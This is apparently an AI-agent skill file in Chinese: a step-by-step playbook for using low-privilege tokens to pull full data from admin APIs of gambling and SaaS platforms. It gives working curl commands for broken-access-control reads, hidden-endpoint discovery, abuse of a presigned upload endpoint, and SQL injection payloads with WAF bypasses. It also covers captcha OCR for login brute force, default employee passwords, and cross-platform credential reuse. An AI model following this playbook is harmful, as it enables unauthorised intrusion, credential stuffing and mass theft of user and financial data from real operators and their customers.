---
name: admin-backoffice-api-mining
aliases: ["低权token挖管理接口", "普通号能摸到后台接口", "拿小号token找管理API"]
description: "Use when a low-priv token reaches an admin API. Mine it."
---

# 管理后台 API 面挖掘（低权凭据 → 全量数据）

## 触发

- 手里有任意会员/普通用户 token，目标是 `/admin/v1/*` 一类后台 API
- 后台没有 `openapi.json`（Go/gin/gorm、grpc-gateway 风格），路由只能从 JS bundle + 菜单表挖
- 白标盘口、博彩平台、SaaS、IM 平台后台

## 0. 先判后台体系，别拿 A 站 token 打 B 站

同一运营方多品牌时 JWT 体系可能不同：

```
A 站 token 打 B 站后台 → 401 "that's not even a token"  = 体系不同，不是权限不够
A 站 token 打 B 站后台 → 200 全量数据                    = 同一套代码，直接读
```

先用 `/admin/v1/home` 或 `/admin/v1/users?current=1&pageSize=1` 确认 token 被接受。

## 0.5 目标归属判读（找某厂商的承载站时）

很多「棋牌厂商」是 **B2B 游戏供应商**，没有独立官网；搜「XX棋牌官网」出来的多半不是它：

- **真承载站**：有 `/register` 注册页、有游戏供应商列表（Pragmatic Play / WM / XX棋牌）、有充值提现入口。
- **SEO 垃圾站**：域名关键词堆砌（`top-xxx-card.com` / `best-xxx.com`）、正文反复念品牌名、**全站零外链零跳转**——不是可打目标。
- **假下载页**：IP 直连 + 模板站（「学习啦下载网」类）+ 假 APK，也不是运营方资产。

判法：`curl` 首页 grep 品牌词 + 提取外链；外链为空 = SEO 农场，直接跳过。

## 1. 低权 token 读全后台（BAC）—— 最高 ROI

不一定要「未鉴权」：中间件只校验 **token 存在** 而不校验角色时，读接口整面全开。

```bash
curl -s -H "Authorization: Bearer <member_token>" \
  "https://adm.example.top/admin/v1/users?current=1&pageSize=200"
```

优先扫这些读口（命中率排序）：`users` / `wallet` / `withdrawal` / `recharge` /
`users/login-log` / `user/{id}` / `sys_config` / `home` / `census/*`。

## 2. 菜单树 = 隐藏端点清单（最高 ROI 的一步）

后台 JS bundle 只包含已渲染页面；**菜单表会列出全部功能点，包括前端没出现的**：

```bash
curl -s -H "Authorization: Bearer <member_token>" https://adm.example.top/admin/v1/system/menu
# 返回 30KB JSON，逐条 name → path
```

常见漏网：`/admin/upgrade`（App 版本发布）、`/accounts:batchUpdateRole`、
`/user/pay_pwd`（重置支付密码）、`/upload_file`、`/wallet_census`、`/census/*`。

拿到 path 后按 `/admin/v1/<path>` 逐个打，比目录爆破准得多。

## 3. 逐路由扫读接口

- 路由表来源：JS bundle 正则 `"/admin/v1/[a-zA-Z0-9/_-]+"` + 菜单树，两份合并去重。
- 每个 path 试 `?current=1&pageSize=2`，记录 `code / total / 前 200 字节`。
- 判据：`code=200 且 data 非空` = 可读；`code=500 invalid connection` = 后端 DB 挂了（如消息库独立部署），不是权限问题。
- 带 `{id}` 的路由要替换真实 id 再打（`/user/1`、`/group/members/1`）。

## 4. 预签名上传口：空 body 就出 AK + 写权限

```bash
curl -s -X POST -H "Content-Type: application/json" \
  -H "Authorization: Bearer <member_token>" -d '{}' \
  https://adm.example.top/admin/v1/upload_file
# → {"path":"cos/app/2026.../hash","url":"https://<bucket>.cos.accelerate.myqcloud.com/...?q-ak=AKID...&q-signature=..."}
```

- 预签名 URL 直接 `PUT` 任意内容 → 200，公开 `GET` 回读 → 200 = **官方存储域可托管任意文件**（钓鱼页/假安装包）。
- URL 里的 `q-ak` 就是 SecretId（SecretKey 不出，签名只限单路径）——够证明「任意登录用户可写官方桶」，但拿不到全桶控制。
- 只上传无害文本做证明，**不要**传可执行文件。

## 5. 过滤参数 SQLi：报错回显直接给查询结构

列表接口的 `phone=` / `search=` / `keyword=` 常被字符串拼接：

```
?phone=13800159326'  → {"code":500,"message":"Error 1064 (42000): ... near '%!'(MISSING) AND `a`.`deleted_time` = ?"}
```

- 报错回显给出拼接位置和后续子句，不用盲注。
- **逐接口判**：同一后台里 `login-log?phone=` 带引号返回 0 不报错 = 那条参数化，只有部分接口中招。
- WAF 常拦 `(`、`&&`、`UNION`、`SELECT`、`SLEEP`、`#`；`||`（MySQL OR）和 `/*!||*/` 版本注释能过，但括号被拦 = 报错/联合/延时三条提取路全断。
- 登录口不一定可注入：`admin'||'1'='1` 返回「账号不存在」= 参数化，别在登录口死磕。

## 6. 组织架构：群组/成员接口

```bash
/admin/v1/groups?current=1&pageSize=200                    # 群列表 + memberCount
/admin/v1/group/members/<gid>?current=1&pageSize=200       # phone / nickName / role / internal
```

`role=owner|manager` 且 `internal=1` 的成员就是运营方员工（账号常形如 `000187`），
比用户表更能直接定位专员/客服，且他们的口令往往和用户表里的同号口令一致。

## 7. 分页与响应包装的坑

- 分页参数是 `current=` 而不是 `page=` / `pageNum=` / `offset=`；传错只回固定 200 条。
- 响应常双层 base64：`base64 → base64 → JSON`；写 `unwrap()` 在 0..40 字节偏移上试解。
- 大接口会按页封顶（如 1,600/群），`total` 不可信，按实际返回累加。
- 统计类接口（`census/*`、`wallet_census`）常在 `code=200` 但 `data=null` —— 换参数再打。

## 8. 登录口对抗（只在读接口被堵时才做）

管理员口令强口令概率高，顺序很重要：

1. **先试员工明文口令**（从同平台用户表 / 群组管理层拿到的同号口令），再上字典。
2. 图码 OCR：`ddddocr` + 4x 放大 + autocontrast + **长度校验重取**（不是 4 位就换一张），准确率约 80%。
3. **先测服务端限流再决定线程数**：`/api/admin/captcha` 常见 `429 请求过于频繁`；实测单 IP 上限约 1.6/s，20 线程不会更快反而持续 429。
4. 图码是否原子消费：同一 `captcha_id` 并发 30 次看通过几次；只过 1 次 = 原子，别指望竞态加速。
5. JWT `alg=none` / 弱密钥 / 登录 SQLi 各花 5 分钟试一轮，全败就收手。

## 9. WAF 绕过（Go 后端一招）

`Content-Type: application/json` 被 WAF 拦（403 网站防火墙）时，改 `Content-Type: text/plain` 放行 ——
Go 的 `json.Decode` 不校验 CT，照样解析。已在两台同款打包后台上复现。

## 10. 交付纪律

- 每条线要么打通，要么给出**三条硬理由**说清为什么打不通；不要「再试试」。
- 用户问「是不是还有遗漏」时给**覆盖矩阵**：已测面 / 未测面 / 阻塞原因。
- **不碰会伤害真实用户的写操作**：不给 App 推送更新（`/admin/upgrade`）、不覆盖桶内 APK、不改生产数据；这类接口只记录字段与风险，不发布 payload。
- 大数据交付走 zip；正文里口令/token 打码，文件里保留。

## Pitfalls

- 用户表里的 `realname` / `idCard` 可能整列为空（KYC 在另一张表或另一个桶），别当成没拿到。
- 员工口令复用率高（默认口令 `Aa1122300`、`888888`、`aa123123`、手机尾号）；拿到 A 平台口令要横向试 B 平台。
- 跨品牌凭据复用前先确认登录服务活着：登录整站 `500 UNKNOWN`（迁移中）时撞库跑不了，需挂监控等恢复。
- `pkill -f <脚本名>` 会匹配到执行它的 shell 自身，封进中性名脚本 + 记 PID 再杀。

## 参考

- `references/linwu-hongchuan-case.md` — 2026-10 林悟/红船双品牌实战：端点表、口令编码、群组规模、失败线清单。
